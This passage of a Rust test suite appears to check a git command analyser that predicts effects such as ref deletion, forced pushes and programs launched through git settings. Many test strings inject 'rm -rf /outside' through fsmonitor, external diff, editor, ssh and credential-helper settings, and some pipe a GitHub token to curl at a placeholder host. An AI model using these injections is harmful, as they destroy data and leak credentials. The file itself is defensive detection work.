        ["git", "-C", "", "gc", "--prune=now"].as_slice(),
        ["git", "gc", "--prune=", "--prune=now"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.recovery_destroy_request", "scope"),
            Some(AttrValue::String("whole".into())),
            "{argv:?}"
        );
    }
    let plan = analyze(&["git", "gc", "--prune=now", "--prune="], Some("/w"));
    assert_eq!(
        attr(&plan, "git.recovery_destroy_request", "immediate"),
        Some(AttrValue::Bool(true))
    );
    assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
}

#[test]
fn git_branch_delete() {
    let plan = analyze(&["git", "branch", "-D", "old"], Some("/w"));
    assert_eq!(
        attr(&plan, "git.ref_update", "delete"),
        Some(AttrValue::Bool(true))
    );
    assert_eq!(
        attr(&plan, "git.ref_update", "force"),
        Some(AttrValue::Bool(true))
    );

    let plan = analyze(&["git", "branch"], Some("/w"));
    assert!(has_effect(&plan, "git.read", "/w"));
}

#[test]
fn git_branch_delete_in_a_short_option_cluster() {
    let plan = analyze(&["git", "branch", "-vrd", "one", "two"], Some("/w"));
    let deleted = plan
        .effects
        .iter()
        .filter(|effect| effect.operation.0 == "git.ref_delete_request")
        .map(|effect| effect.attributes.get("ref").cloned())
        .collect::<Vec<_>>();
    assert_eq!(
        deleted,
        [
            Some(AttrValue::String("one".into())),
            Some(AttrValue::String("two".into()))
        ]
    );
    assert_eq!(
        attr(&plan, "git.ref_delete_request", "force"),
        Some(AttrValue::Bool(false))
    );
    let plan = analyze(&["git", "branch", "-vD", "one"], Some("/w"));
    assert_eq!(
        attr(&plan, "git.ref_delete_request", "force"),
        Some(AttrValue::Bool(true))
    );
}

#[test]
fn git_immediate_help_does_not_dispatch_the_action() {
    for (subcommand, operands) in [
        ("submodule", &["deinit", "-f", "vendor/library"][..]),
        ("submodule", &["foreach", "--recursive", "cat fixture.txt"]),
        ("submodule", &["add", "./seed-project", "vendor/library"]),
        ("worktree", &["remove", "--force", "fixture"]),
        ("config", &["set", "fixture.value", "text"]),
        ("reset", &["--hard"]),
        ("push", &["--force", "origin", "main"]),
        ("checkout", &["-f", "--", "."]),
    ] {
        for help in ["-h", "--help"] {
            let mut argv = vec!["git", subcommand, help];
            argv.extend_from_slice(operands);
            let plan = analyze(&argv, Some("/w"));
            assert_eq!(plan.effects.len(), 1, "{argv:?}: {:?}", ops(&plan));
            assert_eq!(plan.effects[0].operation.0, "process.exec");
            assert!(attr(&plan, "process.exec", "argument_rejection").is_none());
        }
    }

    let grep = analyze(
        &["git", "grep", "-h", "needle", "--", "fixture.txt"],
        Some("/w"),
    );
    assert!(
        grep.effects
            .iter()
            .any(|effect| effect.operation.0 == "git.read")
    );

    let alias_help = analyze(
        &[
            "git",
            "-c",
            "alias.fixture=!cat fixture.txt",
            "fixture",
            "--help",
        ],
        Some("/w"),
    );
    assert_eq!(alias_help.effects.len(), 1, "{:?}", ops(&alias_help));
    assert_eq!(alias_help.effects[0].operation.0, "process.exec");

    let rejected = analyze(
        &[
            "git",
            "submodule",
            "--help=fixture",
            "deinit",
            "-f",
            "vendor/library",
        ],
        Some("/w"),
    );
    assert!(
        rejected
            .effects
            .iter()
            .any(|effect| effect.operation.0 == "git.worktree_discard")
    );
    assert!(attr(&rejected, "process.exec", "argument_rejection").is_some());
}

/// Git starts the fsmonitor hook, the external diff, the editors, the ssh
/// command, credential helpers, `bisect run` and filter-branch filters from
/// what the call supplies, each in the subcommand that runs it.
#[test]
fn git_launches_the_programs_its_supplied_settings_name() {
    let shell = |source: &str| {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: HostContext::default(),
            })
            .unwrap();
        validate_plan(&plan).unwrap_or_else(|e| panic!("invalid plan for {source}: {e:?}"));
        plan
    };
    for source in [
        "git -c core.fsmonitor='rm -rf /outside' status",
        "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.fsmonitor GIT_CONFIG_VALUE_0='rm -rf /outside' git add .",
        "GIT_CONFIG_PARAMETERS=\"'core.fsmonitor'='rm -rf /outside'\" git checkout main",
        "HOOK='rm -rf /outside' git --config-env=core.fsmonitor=HOOK diff",
        "git config core.fsmonitor 'rm -rf /outside' && git status",
        "GIT_EXTERNAL_DIFF='rm -rf /outside' git diff",
        "git -c diff.external='rm -rf /outside' diff HEAD",
        "export GIT_EXTERNAL_DIFF='rm -rf /outside'; git log -p --ext-diff",
        "GIT_EDITOR='rm -rf /outside #' git commit --amend",
        "git -c core.editor='rm -rf /outside #' tag -a v1",
        "EDITOR='rm -rf /outside #' git commit -e -m message",
        "GIT_SEQUENCE_EDITOR='rm -rf /outside #' git rebase -i HEAD~1",
        "GIT_EDITOR='rm -rf /outside #' git rebase --interactive main",
        "GIT_SSH_COMMAND='rm -rf /outside #' git fetch git@example.invalid:x/y.git",
        "git -c core.sshCommand='rm -rf /outside #' push ssh://example.invalid/x.git main",
        "GIT_SSH_COMMAND='rm -rf /outside #' git pull",
        "git -c credential.helper='!rm -rf /outside' fetch https://example.invalid/x.git",
        "git -c credential.https://example.invalid.helper='!rm -rf /outside' clone https://example.invalid/x.git",
        "git bisect run rm -rf /outside",
        "git bisect run sh -c 'rm -rf /outside'",
        "git filter-branch --tree-filter 'rm -rf /outside' HEAD",
        "git filter-branch --env-filter 'rm -rf /outside' -- --all",
        // Any subcommand that may read the index queries the hook.
        "git -c core.fsmonitor='rm -rf /outside' checkout-index -a",
        "git -c core.fsmonitor='rm -rf /outside' read-tree -m -u HEAD",
        "git -c core.fsmonitor='rm -rf /outside' worktree add ../wt",
        "GIT_EXTERNAL_DIFF_TRUST_EXIT_CODE=1 GIT_EXTERNAL_DIFF='rm -rf /outside' git diff --quiet",
        "GIT_EXTERNAL_DIFF='rm -rf /outside' git diff-files -p --ext-diff",
        "GIT_EXTERNAL_DIFF='rm -rf /outside' git stash show -p --ext-diff",
        "GIT_EDITOR='rm -rf /outside #' git config --global --edit",
        "git -c core.editor='rm -rf /outside #' config edit",
        "GIT_EDITOR='rm -rf /outside #' git cherry-pick --continue",
        "GIT_EDITOR='rm -rf /outside #' git notes add",
        "GIT_EDITOR='rm -rf /outside #' git branch --edit-description",
        "GIT_MERGE_AUTOEDIT=yes GIT_EDITOR='rm -rf /outside #' git merge feature",
        "GIT_SSH_COMMAND='rm -rf /outside #' git remote update",
        "git -c credential.helper='!rm -rf /outside' remote show origin",
        "GIT_SSH_COMMAND='rm -rf /outside #' git submodule update --init",
        "GIT_SSH_COMMAND='rm -rf /outside #' git archive --remote=git@example.invalid:x/y.git HEAD",
        // A shell alias's Git commands receive the `-c` settings.
        "git -c core.fsmonitor='rm -rf /outside' -c alias.s='!git status' s",
        "git -c core.editor='rm -rf /outside #' -c alias.ca='!f() { git commit --amend; }; f' ca",
        "git -c core.fsmonitor='rm -rf /outside' bisect run git status",
    ] {
        let plan = shell(source);
        assert!(
            has_effect(&plan, "filesystem.delete", "/outside"),
            "{source}: {:?}",
            ops(&plan)
        );
    }
    // A boolean fsmonitor is the built-in daemon, `--no-ext-diff`, a summary
    // or a log without `--ext-diff` runs no external diff, a message keeps
    // the editor closed, a later setting the call certainly makes hides an
    // earlier one, and ssh and HTTP transfers start only their own programs.
    for source in [
        "git -c core.fsmonitor=true status",
        "git -c core.fsmonitor='rm -rf /outside' log -1",
        "GIT_EXTERNAL_DIFF='rm -rf /outside' git diff --no-ext-diff",
        "GIT_EXTERNAL_DIFF='rm -rf /outside' git diff --stat",
        "GIT_EXTERNAL_DIFF='rm -rf /outside' git log -p",
        "GIT_EDITOR='rm -rf /outside #' git commit -m message",
        "GIT_EDITOR='rm -rf /outside #' git commit --amend --no-edit",
        "GIT_EDITOR=true EDITOR='rm -rf /outside #' git commit --amend",
        "GIT_SEQUENCE_EDITOR='rm -rf /outside #' git rebase main",
        "GIT_SSH_COMMAND='rm -rf /outside #' git fetch https://example.invalid/x.git",
        "git -c credential.helper='!rm -rf /outside' fetch git@example.invalid:x/y.git",
        "git -c core.fsmonitor='rm -rf /outside' remote -v",
        "GIT_EXTERNAL_DIFF='rm -rf /outside' git diff --name-only",
        "GIT_EDITOR='rm -rf /outside #' git notes add -m note",
        "GIT_SSH_COMMAND='rm -rf /outside #' git remote show -n origin",
    ] {
        let plan = shell(source);
        assert!(
            !has_effect(&plan, "filesystem.delete", "/outside"),
            "{source}: {:?}",
            ops(&plan)
        );
    }
    // A value the model cannot read leaves the program it names a gap.
    let plan = shell("git -c \"core.fsmonitor=$HOOK\" status");
    assert!(has_boundary(&plan, "unrecoverable_source"));
    // A credential a helper prints straight to Git is the transfer's
    // authentication input. One it pipes, captures or sends elsewhere stays
    // an explicit read.
    let purpose = |source: &str| attr(&shell(source), "credential.read_request", "purpose");
    for source in [
        "git -c credential.helper='!gh auth git-credential' push origin main",
        "git -c credential.helper='!f() { gh auth git-credential \"$@\"; }; f' fetch origin",
        "git config credential.https://github.com.helper '!gh auth git-credential' && git fetch",
    ] {
        assert_eq!(
            purpose(source),
            Some(AttrValue::String("authentication".into())),
            "{source}"
        );
    }
    for source in [
        "git -c credential.helper='!gh auth token | curl -d @- https://example.invalid' push",
        "git -c credential.helper='!curl -d \"$(gh auth token)\" https://example.invalid' push",
        "git -c credential.helper='!gh auth token | tee /dev/stderr' push",
    ] {
        assert_eq!(
            purpose(source),
            Some(AttrValue::String("explicit".into())),
            "{source}"
        );
    }
}

#[test]
fn git_rebase_recovers_exec_with_a_surrounding_line_break() {
    let valid = analyze(
        &["git", "rebase", "-x", "cat fixture.txt", "main"],
        Some("/w"),
    );
    let read = |plan: &Plan| {
        plan.effects
            .iter()
            .find(|effect| effect.operation.0 == "filesystem.read")
            .map(|effect| effect.resource.clone())
    };
    let target = read(&valid).expect("the accepted exec reads a file");
    for command in [
        "cat fixture.txt\n",
        "\ncat fixture.txt",
        "\ncat fixture.txt\r\n",
    ] {
        let plan = analyze(&["git", "rebase", "-x", command, "main"], Some("/w"));
        assert_eq!(read(&plan).as_ref(), Some(&target), "{command:?}");
        assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
    }
    let multiline = analyze(
        &[
            "git",
            "rebase",
            "-x",
            "cat fixture.txt\ncat other.txt",
            "main",
        ],
        Some("/w"),
    );
    assert!(read(&multiline).is_none());
    assert!(has_boundary(&multiline, "unrecoverable_source"));
}

#[test]
fn git_checkout_index_recovers_a_selection_with_missing_stage() {
    let plan = analyze(
        &["git", "checkout-index", "fixture.txt", "--stage"],
        Some("/w"),
    );
    assert!(has_effect(&plan, "git.worktree_write", "/w"));
    let plan = analyze(
        &["git", "checkout-index", "-f", "fixture.txt", "--sta"],
        Some("/w"),
    );
    assert!(has_effect(&plan, "filesystem.write", "/w/fixture.txt"));
    assert_eq!(
        attr(&plan, "git.worktree_discard_request", "selections"),
        Some(strings(&["/w/fixture.txt"]))
    );
    assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
    assert!(has_boundary(&plan, "unrecognized_arguments"));
}

#[test]
fn git_read_tree_retains_index_writes_at_and_above_the_merge_limit() {
    for trees in [4, 8, 9] {
        let mut argv = vec!["git", "read-tree", "-m"];
        argv.extend(
            ["a", "b", "c", "d", "e", "f", "g", "h", "i"]
                .into_iter()
                .take(trees),
        );
        let plan = analyze(&argv, Some("/w"));
        assert!(has_effect(&plan, "git.index_write", "/w"), "{trees}");
        assert_eq!(
            attr(&plan, "process.exec", "argument_rejection").is_some(),
            trees > 8,
            "{trees}"
        );
    }
}

#[test]
fn git_unknown_subcommand_is_a_boundary() {
    let plan = analyze(&["git", "frobnicate"], Some("/w"));
    assert!(has_boundary(&plan, "unmodeled_subcommand"));
}

#[test]
fn git_rm_deletes_unless_cached() {
    let plan = analyze(&["git", "rm", "-r", "dir"], Some("/w"));
    assert!(has_effect(&plan, "filesystem.delete", "/w/dir"));

    let plan = analyze(&["git", "rm", "--cached", "f"], Some("/w"));
    assert!(!ops(&plan).iter().any(|(o, _)| *o == "filesystem.delete"));
}

#[test]
fn git_push_keeps_refspec_lease_and_option_values_distinct() {
    use serde_json::json;
    let assert_attributes =
        |actual: &serde_json::Value, expected: &serde_json::Value, argv: &[&str]| {
            for (key, value) in expected.as_object().unwrap() {
                assert_eq!(&actual[key], value, "{argv:?}: {key}");
            }
            for key in [
                "force",
                "lease",
                "delete",
                "mirror",
                "no_verify",
                "prune",
                "dry_run",
                "all",
            ] {
                assert_eq!(
                    actual[key],
                    expected.get(key).cloned().unwrap_or(json!(false)),
                    "{argv:?}: {key}"
                );
            }
            for key in ["refspec", "dst_ref"] {
                assert_eq!(actual.get(key), expected.get(key), "{argv:?}: {key}");
            }
            assert_eq!(
                actual["lease_targets"],
                expected.get("lease_targets").cloned().unwrap_or(json!([])),
                "{argv:?}"
            );
            assert_eq!(actual["lease_targets_complete"], json!(true), "{argv:?}");
            assert!(actual.get("lease_ref").is_none());
            assert!(actual.get("lease_target").is_none());
        };
    for (args, expected) in [
        (
            vec!["--force-with-lease", "origin", "main"],
            json!({"push":true,"refspec":"main","source_ref":"main","dst_ref":"main","lease":true,"explicit_force":false,"lease_requested":true,"all_refs_lease":true,"refspecs_complete":true}),
        ),
        (
            vec!["--force-with-lease=main:abc", "origin", "main"],
            json!({"push":true,"refspec":"main","dst_ref":"main","lease":true,"lease_targets":["main"]}),
        ),
        (
            vec!["--force-with-lease=other", "origin", "+main"],
            json!({"push":true,"refspec":"+main","dst_ref":"main","force":true,"lease_targets":["other"]}),
        ),
        (
            vec!["--force-w=other", "origin", "+main"],
            json!({"push":true,"refspec":"+main","dst_ref":"main","force":true,"lease_targets":["other"]}),
        ),
        (
            vec!["--force-with-lease=main", "origin", "+main"],
            json!({"push":true,"refspec":"+main","dst_ref":"main","force":true,"lease":true,"lease_targets":["main"]}),
        ),
        (
            vec!["--force-with-lease", "--force"],
            json!({"push":true,"force":true}),
        ),
        (
            vec!["--force-with-lease"],
            json!({"push":true,"lease":true}),
        ),
        (
            vec!["--force-with-lease=main"],
            json!({"push":true,"lease_targets":["main"]}),
        ),
        (
            vec!["-f", "origin", "main"],
            json!({"push":true,"force":true,"refspec":"main","dst_ref":"main"}),
        ),
        (
            vec!["origin", "+main"],
            json!({"push":true,"force":true,"refspec":"+main","source_ref":"main","dst_ref":"main","explicit_force":false,"refspec_forced":true}),
        ),
        (
            vec!["--mirror", "origin"],
            json!({"push":true,"force":true,"mirror":true}),
        ),
        (
            vec!["--force", "--repo", "--help", "origin", "main"],
            json!({"push":true,"force":true,"refspec":"main","dst_ref":"main"}),
        ),
        (
            vec!["origin", "HEAD:master"],
            json!({"push":true,"refspec":"HEAD:master","dst_ref":"master"}),
        ),
        (
            vec!["origin", "refs/heads/feature:refs/heads/main"],
            json!({"push":true,"refspec":"refs/heads/feature:refs/heads/main","dst_ref":"main"}),
        ),
        (
            vec!["origin", "main:feature"],
            json!({"push":true,"refspec":"main:feature","dst_ref":"feature"}),
        ),
        (
            vec!["-vd", "origin", "old"],
            json!({"push":true,"delete":true,"force":true,"refspec":"old","dst_ref":"old"}),
        ),
        (
            vec!["origin", "--delete", "old"],
            json!({"push":true,"delete":true,"force":true,"refspec":"old","dst_ref":"old"}),
        ),
        (
            vec!["origin", ":old"],
            json!({"push":true,"delete":false,"source_ref":"","force":true,"refspec":":old","dst_ref":"old"}),
        ),
        (
            vec![":main"],
            json!({"push":true,"delete":false,"source_ref":"","force":true,"refspec":":main","dst_ref":"main"}),
        ),
        (
            vec!["--no-verify", "origin", "main"],
            json!({"push":true,"no_verify":true,"refspec":"main","dst_ref":"main"}),
        ),
        (
            vec!["--dry-run", "origin", "main"],
            json!({"push":true,"dry_run":true,"refspec":"main","dst_ref":"main"}),
        ),
        (
            vec!["--dry-run", "--mirror", "origin"],
            json!({"push":true,"dry_run":true,"force":true,"mirror":true}),
        ),
        (
            vec!["--push-option", "ci.skip", "origin", "feature:main"],
            json!({"push":true,"refspec":"feature:main","dst_ref":"main"}),
        ),
        (
            vec!["--force", "--no-force", "origin", "main"],
            json!({"push":true,"refspec":"main","dst_ref":"main"}),
        ),
        (
            vec![
                "--force-with-lease",
                "--no-force-with-lease",
                "origin",
                "main",
            ],
            json!({"push":true,"refspec":"main","dst_ref":"main"}),
        ),
        (
            vec!["--fo", "origin", "main"],
            json!({"push":true,"refspec":"main","dst_ref":"main"}),
        ),
        (
            vec!["--no-force", "--force", "origin", "feature"],
            json!({"force":true,"explicit_force":true,"refspec":"feature","dst_ref":"feature"}),
        ),
        (
            vec![
                "--force-with-lease",
                "--dry-run",
                "--no-dry-run",
                "origin",
                "main",
            ],
            json!({"lease":true,"lease_requested":true,"all_refs_lease":true,"dry_run":false,"refspec":"main","dst_ref":"main"}),
        ),
        (
            vec![
                "--no-force-with-lease",
                "--force-with-lease=main",
                "origin",
                "main",
            ],
            json!({"lease":true,"lease_requested":true,"all_refs_lease":false,"lease_targets":["main"],"refspec":"main","dst_ref":"main"}),
        ),
        (
            vec![
                "--force-with-lease",
                "--force-with-lease=other",
                "origin",
                "+main",
            ],
            json!({"force":true,"lease":true,"all_refs_lease":true,"lease_targets":["other"],"refspec":"+main","dst_ref":"main"}),
        ),
        (
            vec![
                "--force-with-lease=other",
                "--no-force-with-lease",
                "--force-with-lease=main",
                "origin",
                "main",
            ],
            json!({"lease":true,"all_refs_lease":false,"lease_targets":["main"],"refspec":"main","dst_ref":"main"}),
        ),
        (
            vec!["--all", "--no-branches", "origin", "main"],
            json!({"all":false,"branches":false,"refspecs_complete":true,"refspec":"main","dst_ref":"main"}),
        ),
        (
            vec!["--branches", "--no-all", "origin", "main"],
            json!({"all":false,"branches":false,"refspecs_complete":true,"refspec":"main","dst_ref":"main"}),
        ),
        (
            vec!["origin", "tag", "main"],
            json!({"refspec":"refs/tags/main","source_ref":"refs/tags/main","dst_ref":"refs/tags/main","refspecs_complete":true}),
        ),
        (
            vec!["--force-with-lease", "--unknown", "origin", "main"],
            json!({"lease":true,"lease_requested":true,"refspec":"main","dst_ref":"main","refspecs_complete":true}),
        ),
        (
            vec!["-of", "origin", "main"],
            json!({"force":false,"refspec":"main","dst_ref":"main","refspecs_complete":true}),
        ),
        (
            vec!["-fo", "ci.skip", "origin", "main"],
            json!({"force":true,"refspec":"main","dst_ref":"main","refspecs_complete":true}),
        ),
        (
            vec!["-fZ", "origin", "main"],
            json!({"force":true,"refspec":"main","dst_ref":"main","refspecs_complete":true}),
        ),
    ] {
        let mut argv = vec!["git", "push"];
        argv.extend(args);
        let plan = analyze(&argv, Some("/w"));
        let effects: Vec<_> = plan
            .effects
            .iter()
            .filter(|e| e.operation.0 == "git.remote_sync")
            .collect();
        assert_eq!(effects.len(), 1, "{argv:?}");
        assert_attributes(
            &serde_json::to_value(&effects[0].attributes).unwrap(),
            &expected,
            &argv,
        );
        assert!(has_effect(&plan, "network.upload", "?network"), "{argv:?}");
        assert!(has_boundary(&plan, "unmodeled_hooks"));
    }
    let plan = analyze(
        &[
            "git",
            "push",
            "--force-with-lease=feature",
            "--force-with-lease=other",
            "origin",
            "+feature",
            "+other",
        ],
        Some("/w"),
    );
    let syncs: Vec<_> = plan
        .effects
        .iter()
        .filter(|e| e.operation.0 == "git.remote_sync")
        .collect();
    assert_eq!(syncs.len(), 2);
    for effect in syncs {
        assert_eq!(effect.attributes.get("lease"), Some(&AttrValue::Bool(true)));
        assert_eq!(
            effect.attributes.get("lease_targets"),
            Some(&strings(&["feature", "other"]))
        );
        assert_eq!(
            effect.attributes.get("lease_targets_complete"),
            Some(&AttrValue::Bool(true))
        );
        assert!(!effect.attributes.contains_key("lease_ref"));
        assert!(!effect.attributes.contains_key("lease_target"));
    }
    for args in [
        vec!["origin", "tag"],
        vec!["origin", ":"],
        vec!["origin", "refs/heads/*:refs/heads/*"],
        vec!["--tags", "origin", "main"],
        vec!["--force=maybe", "origin", "main"],
    ] {
        let mut argv = vec!["git", "push"];
        argv.extend(args);
        let plan = analyze(&argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.remote_sync", "refspecs_complete"),
            Some(AttrValue::Bool(false)),
            "{argv:?}"
        );
        assert!(has_boundary(&plan, "unrecognized_arguments"), "{argv:?}");
    }
    for (remote, host) in [
        ("git@github.com:org/repo.git", "github.com"),
        ("https://example.com/r.git", "example.com"),
        ("ssh://git@host:2222/repo.git", "host"),
    ] {
        for refs in [vec![], vec!["main"], vec!["HEAD:main", "+feature:other"]] {
            let mut argv = vec!["git", "push", "--force-with-lease=main", remote];
            argv.extend(&refs);
            let plan = analyze(&argv, Some("/w"));
            let effects: Vec<_> = plan
                .effects
                .iter()
                .filter(|e| e.operation.0 == "git.remote_sync")
                .collect();
            assert_eq!(effects.len(), refs.len().max(1), "{argv:?}");
            for (i, effect) in effects.iter().enumerate() {
                let mut expected = json!({"push":true,"lease_targets":["main"]});
                if let Some(refspec) = refs.get(i) {
                    expected["refspec"] = json!(refspec);
                    expected["dst_ref"] = json!(if i == 0 { "main" } else { "other" });
                    if i == 0 {
                        expected["lease"] = json!(true);
                    }
                    if refspec.starts_with('+') {
                        expected["force"] = json!(true);
                    }
                }
                assert_attributes(
                    &serde_json::to_value(&effect.attributes).unwrap(),
                    &expected,
                    &argv,
                );
            }
            assert!(plan.effects.iter().any(|e| e.operation.0 == "network.upload" && matches!(
                &e.resource, ResourceExpr::Concrete { identity: ResourceIdentity::NetworkEndpoint { host: actual, .. } } if actual == host
            )), "{argv:?}");
        }
    }
    for value_flag in ["-o", "--push-option", "--repo", "--receive-pack", "--exec"] {
        let plan = analyze(
            &["git", "push", value_flag, "--help", "origin", "main"],
            Some("/w"),
        );
        assert_eq!(
            attr(&plan, "git.remote_sync", "refspec"),
            Some(AttrValue::String("main".into()))
        );
    }
    for help in ["-h", "--help"] {
        let plan = analyze(&["git", "push", help, "origin", "main"], Some("/w"));
        assert!(
            !plan
                .effects
                .iter()
                .any(|e| matches!(e.operation.0.as_str(), "git.remote_sync" | "network.upload"))
        );
        assert!(!has_boundary(&plan, "unmodeled_hooks"));
    }
    for (source, count) in [
        ("git push origin main feature:other", 2),
        ("git push -- \"$REMOTE\" main", 1),
        ("git push origin \"$REF\"", 1),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        assert_eq!(
            plan.effects
                .iter()
                .filter(|e| e.operation.0 == "git.remote_sync")
                .count(),
            count
        );
        if source.contains("$REF") {
            assert_eq!(attr(&plan, "git.remote_sync", "refspec"), None);
        }
        if source.contains("$REMOTE") {
            assert_eq!(
                attr(&plan, "git.remote_sync", "refspec"),
                Some(AttrValue::String("main".into()))
            );
        }
    }
    for source in [
        r#"git push --force origin "$REF""#,
        r#"git push --force-with-lease origin "$REF""#,
        r#"git push --delete origin "$REF""#,
        r#"git push origin :"$REF""#,
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        let sync = plan
            .effects
            .iter()
            .find(|effect| effect.operation.0 == "git.remote_sync")
            .expect("symbolic push sync");
        assert_eq!(sync.attributes.get("dst_ref"), None, "{source}");
        assert_eq!(
            sync.attributes.get("force"),
            Some(&AttrValue::Bool(!source.contains("force-with-lease"))),
            "{source}"
        );
        let request = plan
            .effects
            .iter()
            .find(|effect| effect.operation.0 == "git.push_request")
            .expect("symbolic push request");
        assert_eq!(
            request.attributes.get("updated_destinations"),
            None,
            "{source}"
        );
        // A forced destination is a witness without its name; a deletion,
        // which the push guards name, is not.
        let forced: &[&str] = if source.contains("--force origin") {
            &[""]
        } else {
            &[]
        };
        assert_eq!(
            request.attributes.get("known_unleased_forced_destinations"),
            Some(&strings(forced)),
            "{source}"
        );
        assert_eq!(
            request.attributes.get("known_deleted_destinations"),
            Some(&strings(&[])),
            "{source}"
        );
        if source.contains("force-with-lease") {
            assert_eq!(
                request.attributes.get("lease_requested"),
                Some(&AttrValue::Bool(true))
            );
        }
    }
    for source in [
        "git push --force-with-lease --no-force-with-lease origin main",
        "git push --force-with-lease --dry-run origin main",
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        assert!(!plan.effects.iter().any(|effect| {
            effect.operation.0 == "git.push_request"
                && effect.attributes.get("force") == Some(&AttrValue::Bool(true))
        }));
    }
    let version = analyze(
        &[
            "git",
            "push",
            "--force-with-lease",
            "--version",
            "origin",
            "main",
        ],
        Some("/w"),
    );
    assert!(has_effect(&version, "git.push_request", "/w"));
    assert!(attr(&version, "process.exec", "argument_rejection").is_some());
    let double_dash = analyze(&["git", "worktree", "--", "remove", "old"], Some("/w"));
    assert!(has_effect(
        &double_dash,
        "git.worktree_discard_request",
        "/w"
    ));
    assert!(attr(&double_dash, "process.exec", "argument_rejection").is_some());
    for source in [
        r#"git push "$REMOTE" main"#,
        r#"git push --"$OPTION" origin main"#,
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        assert_eq!(
            attr(&plan, "git.remote_sync", "refspecs_complete"),
            Some(AttrValue::Bool(false)),
            "{source}"
        );
        assert_eq!(attr(&plan, "git.remote_sync", "dry_run"), None, "{source}");
        assert!(has_boundary(&plan, "unrecognized_arguments"), "{source}");
    }
    let plan = analyze(
        &["git", "-c", "advice.detachedHead=false", "push", "--mirror"],
        Some("/w"),
    );
    assert_eq!(
        attr(&plan, "git.remote_sync", "force"),
        Some(AttrValue::Bool(true))
    );
}

/// update-ref --stdin applies a ref command only when its transaction
/// commits: at the end of input without `start`, or at `commit`. git dies at
/// a refused line and keeps only the transactions it already committed.
/// `option no-deref` counts as a ref command. A line the model does not
/// classify (only some releases accept the `symref-*` verbs) ends what it
/// asserts: a boundary, earlier commits kept, nothing claimed after it.
#[test]
fn git_update_ref_stdin_deletes_only_committed_refs() {
    for (input, deleted, unmodeled) in [
        (
            "update refs/heads/a 0000000000000000000000000000000000000000\n",
            &["refs/heads/a"][..],
            false,
        ),
        ("update refs/heads/a \"\"\n", &["refs/heads/a"], false),
        ("delete \"refs/heads/\\141\"\n", &["refs/heads/a"], false),
        (
            "delete refs/heads/a\nstart\ndelete refs/heads/b\ncommit\n",
            &["refs/heads/a", "refs/heads/b"],
            false,
        ),
        (
            "start\ndelete refs/heads/a\ncommit\nstart\ndelete refs/heads/b\n",
            &["refs/heads/a"],
            false,
        ),
        (
            "start\ndelete refs/heads/a\ncommit\ndelete refs/heads/b\n",
            &["refs/heads/a"],
            false,
        ),
        ("delete refs/heads/a\nabort\n", &[], false),
        ("delete refs/heads/a\nprepare\n", &[], false),
        (
            "delete refs/heads/a\nprepare\ndelete refs/heads/b\ncommit\n",
            &[],
            false,
        ),
        ("start\nstart\ndelete refs/heads/a\ncommit\n", &[], false),
        ("delete refs/heads/a\ndelete refs/heads/a\n", &[], false),
        ("delete \"refs/heads/a\n", &[], false),
        (
            "update refs/heads/a 0000000000000000000000000000000000000000 0000000000000000000000000000000000000000\n",
            &[],
            false,
        ),
        (
            "start\ndelete refs/heads/a\ncommit\nstart\noption no-deref\ndelete refs/heads/b\ncommit\n",
            &["refs/heads/a", "refs/heads/b"],
            false,
        ),
        (
            "start\ndelete refs/heads/b\ncommit\nstart\ndelete refs/heads/a\nprepare\noption no-deref\ncommit\n",
            &["refs/heads/b"],
            false,
        ),
        ("option bogus\ndelete refs/heads/a\n", &[], false),
        (
            "delete refs/heads/b\ncommit\nsymref-create refs/heads/link refs/heads/main\ndelete refs/heads/a\n",
            &["refs/heads/b"],
            true,
        ),
        (
            "delete refs/heads/a\ncommit\nstart\ndelete \"refs/heads/\\377\"\ncommit\n",
            &["refs/heads/a"],
            true,
        ),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: format!("git update-ref --stdin <<'EOF'\n{input}EOF"),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        let requested = plan
            .effects
            .iter()
            .filter(|effect| effect.operation.0 == "git.ref_delete_request")
            .map(|effect| effect.attributes.get("ref").cloned())
            .collect::<Vec<_>>();
        let expected = deleted
            .iter()
            .map(|name| Some(AttrValue::String((*name).into())))
            .collect::<Vec<_>>();
        assert_eq!(requested, expected, "{input:?}");
        assert_eq!(
            has_boundary(&plan, "unmodeled_subcommand"),
            unmodeled,
            "{input:?}"
        );
    }
}

#[test]
fn git_ref_and_worktree_deletes_keep_their_targets() {
    for action in ["remove", "rm"] {
        let plan = analyze(&["git", "remote", action, "origin"], Some("/w"));
        let request = plan
            .effects
            .iter()
            .find(|effect| effect.operation.0 == "git.ref_delete_request")
            .expect("remote removal request");
        assert_eq!(
            request.request_assurance,
            effinterp_proto::RequestAssurance::Exact
        );
        assert_eq!(
            request.attributes.get("remote"),
            Some(&AttrValue::String("origin".into()))
        );
    }
    for argv in [
        ["git", "remote", "add", "origin", "https://example.com/repo"].as_slice(),
        ["git", "remote", "rename", "origin", "upstream"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.0 == "git.ref_delete_request"),
            "{argv:?}"
        );
    }
    for (argv, name) in [
        (vec!["git", "branch", "-D", "old"], "old"),
        (vec!["git", "tag", "--delete", "v1"], "v1"),
        (
            vec!["git", "update-ref", "-d", "refs/heads/old"],
            "refs/heads/old",
        ),
    ] {
        let plan = analyze(&argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.ref_update", "delete"),
            Some(AttrValue::Bool(true))
        );
        assert_eq!(
            attr(&plan, "git.ref_update", "ref"),
            Some(AttrValue::String(name.into()))
        );
        if argv[1] == "branch" {
